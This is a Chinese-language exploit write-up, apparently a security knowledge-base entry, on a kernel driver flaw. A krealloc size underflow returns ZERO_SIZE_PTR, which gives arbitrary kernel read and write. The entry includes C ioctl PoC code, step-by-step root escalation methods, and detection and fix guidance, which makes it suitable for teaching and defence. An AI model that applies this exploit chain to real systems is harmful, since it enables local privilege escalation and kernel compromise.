---
id: binary-pwn-kernel-krealloc-negative-size-zero-size-ptr-arbitrary-rw
title: 内核驱动 krealloc 负数长度下溢返回 ZERO_SIZE_PTR：data_size 变 SIZE_MAX 后的任意地址读写
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-krealloc-size-underflow-zero-size-ptr-arb-rw
tags:
- kernel
- pwn
- linux-kernel
- krealloc
- zero-size-ptr
- integer-underflow
- arbitrary-read-write
- ioctl
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1270
  verified_at: '2026-12-14T20:15:27+08:00'
  notes: 已对照原文与图01-03核对：realloc_mem_buffer 中 grow=0、size=data_size+1 使 new_size 回绕为 -1、new_size+1=0、krealloc(...,0) 返回 ZERO_SIZE_PTR=0x10 且只判 NULL、data_size 变 SIZE_MAX 后 read/write 边界检查恒过，与原文代码逐行一致；INIT 0x100 + REALLOC size 0x101 的 PoC 与 exp_cred.c 相同；图01/02/03 分别证实 comm→cred、VDSO shellcode、prctl hook→poweroff_cmd 三种收尾均 uid=0 读 flag。原文为自定义漏洞驱动实验，无受影响版本，未设 versions。PoC 未在本机复跑。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-krealloc-negative-size-zero-size-ptr-arbitrary-rw/
draft: false
kb_aliases:
- krealloc(0) 返回 0x10
- ZERO_SIZE_PTR 未检查
- new_size 等于 -1 任意读写
- ioctl 长度参数传负数
- data_size 0xffffffffffffffff 绕过边界检查
---

## 一句话结论

内核驱动把用户可控的 realloc 长度与全局缓冲区大小做无符号加减并直接传给 `krealloc(buf, new_size+1)`，当传入负数使 `new_size == 0xffffffffffffffff` 时 `krealloc(...,0)` 返回哨兵 `ZERO_SIZE_PTR`（0x10）而非 NULL，代码只检查 `new_data == NULL`，于是把 `data=0x10、data_size=SIZE_MAX` 写回全局对象；此后 read/write 的边界检查 `(count+pos) > data_size` 恒不成立，配合可任意设置的 `pos` 即以 `0x10+pos` 为地址读写任意内核内存。

## 原理

- 目标驱动通过 ioctl 暴露一组全局缓冲操作：INIT 按 size `kmalloc` 数据区；REALLOC 按 `grow` 做 `new_size = data_size ± args->size` 后 `krealloc(data, new_size+1)`；SEEK 设置 `pos`；READ/WRITE 先检查 `(count+pos) > data_size`，再 `copy_to_user/copy_from_user(data + pos, ...)`。
- 长度参数 `args->size` 未做符号/范围校验。`data_size` 为 `size_t`：先 INIT 0x100，再以 `grow=0`、`size=0x101` 调用 REALLOC，`new_size = 0x100 - 0x101 = 0xffffffffffffffff`；`new_size+1` 回绕为 0。
- `krealloc(p, 0)` 的实现是 `kfree(p); return ZERO_SIZE_PTR;`，`ZERO_SIZE_PTR = (void*)16`，不是 NULL。驱动只判断 `new_data == NULL` 返回 -ENOMEM，因此 0x10 被当作合法返回值存入 `g_mem_buffer->data`，同时 `data_size` 被赋为 `0xffffffffffffffff`。
- READ 的边界检查 `(count + pos) > g_mem_buffer->data_size` 在 `data_size=SIZE_MAX` 时对任意 count/pos 都通过；随后 `copy_to_user(buff, g_mem_buffer->data + pos, count)` 的源地址是 `0x10 + pos`。`pos` 是 `loff_t`，通过 SEEK 任意设置，令 `pos = target - 0x10` 即可读写任意内核地址；写路径同理 `copy_from_user(0x10 + pos, ...)`。
- 为什么成立：`ZERO_SIZE_PTR` 是内核为“零长度分配”设计的非空哨兵，正确代码必须显式判断 `new_data == ZERO_SIZE_PTR`；缺失该检查叠加无符号长度下溢，把“零长度缓冲区”变成了“全地址空间可读写”的基址。
- 原文在该原语之上分别用扫 task_struct comm→cred 清零、VDSO shellcode、poweroff_cmd 等收尾方法提权，均取得 root（截图为 uid=0 与读取 flag）。

## 触发条件

- 加载了此类“全局缓冲区 + ioctl 读写”的驱动，REALLOC 的长度参数可由普通用户控制且无符号/范围校验；
- 代码只检查 `krealloc` 返回值是否为 NULL，未检查 `ZERO_SIZE_PTR`；
- READ/WRITE 用 `data_size` 做无符号边界检查，且 `pos`/偏移可由用户设置；
- 驱动未做 `access_ok` 之外的地址范围限制（`copy_to_user` 会校验用户缓冲，但不校验内核源/目标地址）。

## 利用步骤

1. `INIT`：提交初始 size（如 0x100）分配数据区。
2. `REALLOC`：`grow=0`、`size=initial_size+1`，触发 `new_size=-1 → krealloc(...,0) → ZERO_SIZE_PTR(0x10)`，`data_size` 变为 SIZE_MAX。
3. `SEEK`：`pos = target_addr - 0x10`。
4. `READ`/`WRITE`：按任意长度读写目标内核地址；先任意读爆破/扫描定位目标结构，再任意写修改。
5. 提权收尾：按目标选择覆写 cred（扫 comm 标记定位 task_struct 后清零 uid 字段）、改 VDSO 页写 shellcode、或改 `poweroff_cmd` 等路径变量后触发 root 命令。

## PoC

```c
/* 触发下溢，得到 data=0x10, data_size=0xffffffffffffffff */
init_args.size = 0x100;
ioctl(fd, ARBITRARY_RW_INIT, &init_args);
realloc_args.grow = 0;
realloc_args.size = 0x100 + 1;          /* data_size - size 回绕为 -1 */
ioctl(fd, ARBITRARY_RW_REALLOC, &realloc_args);

/* 任意地址读：pos = target - 0x10 */
seek_args.new_pos = target_addr - 0x10;
ioctl(fd, ARBITRARY_RW_SEEK, &seek_args);
read_args.buff = buf; read_args.count = len;
ioctl(fd, ARBITRARY_RW_READ, &read_args);   /* copy_to_user(buf, 0x10+pos, len) */

/* 任意地址写 */
seek_args.new_pos = target_addr - 0x10;
ioctl(fd, ARBITRARY_RW_SEEK, &seek_args);
write_args.buff = data; write_args.count = len;
ioctl(fd, ARBITRARY_RW_WRITE, &write_args); /* copy_from_user(0x10+pos, data, len) */
```

驱动关键缺陷形态：

```c
if (args->grow) new_size = g_mem_buffer->data_size + args->size;
else            new_size = g_mem_buffer->data_size - args->size;
new_data = krealloc(g_mem_buffer->data, new_size + 1, GFP_KERNEL);
if (new_data == NULL) return -ENOMEM;   /* 缺 ZERO_SIZE_PTR 检查 */
g_mem_buffer->data = new_data;
g_mem_buffer->data_size = new_size;
```

## 变体与关联

- 提权收尾见 [[binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe]]（comm 扫描 cred）、[[binary-pwn-kernel-vdso-page-hijack-gettimeofday-shellcode-lpe]]（VDSO shellcode）、[[binary-pwn-kernel-ebpf-scalar-min-max-add-overflow-lsm-poweroff]]（prctl hook → poweroff_cmd）。
- 变体：`kmalloc(0)` 同样返回 ZERO_SIZE_PTR，凡“长度减一/加一”导致 0 长度分配且未检查哨兵的路径都可能退化为任意读写；32 位内核中对应 `ZERO_SIZE_PTR` 与 SIZE_MAX 的同类问题。
- 边界：若驱动检查 `new_data == ZERO_SIZE_PTR`、对 `args->size` 做上下界校验、或用有符号运算并检查溢出，则本链失效；`copy_to_user` 失败只影响读结果，不影响地址计算。

## 检测与防御

- 检测：驱动 realloc/seek/read/write ioctl 出现“长度参数 + 全局偏移”模式且无范围校验；审计 `krealloc/kmalloc` 返回值只判 NULL 的代码；运行期出现对低地址 0x10 附近的异常拷贝或超大 `data_size`。
- 修复：对长度参数做符号与上下界校验，算术用 `check_add_overflow/check_sub_overflow`；判断 `new_data == ZERO_SIZE_PTR`；READ/WRITE 校验 `pos`、`count` 与 `data_size` 且用溢出安全比较；限制驱动只暴露必要接口。
- 加固：普通用户不可访问该驱动节点；内核开启 KASAN/KFENCE 捕获异常拷贝；对 ioctl 参数做 fuzz 与静态审计。
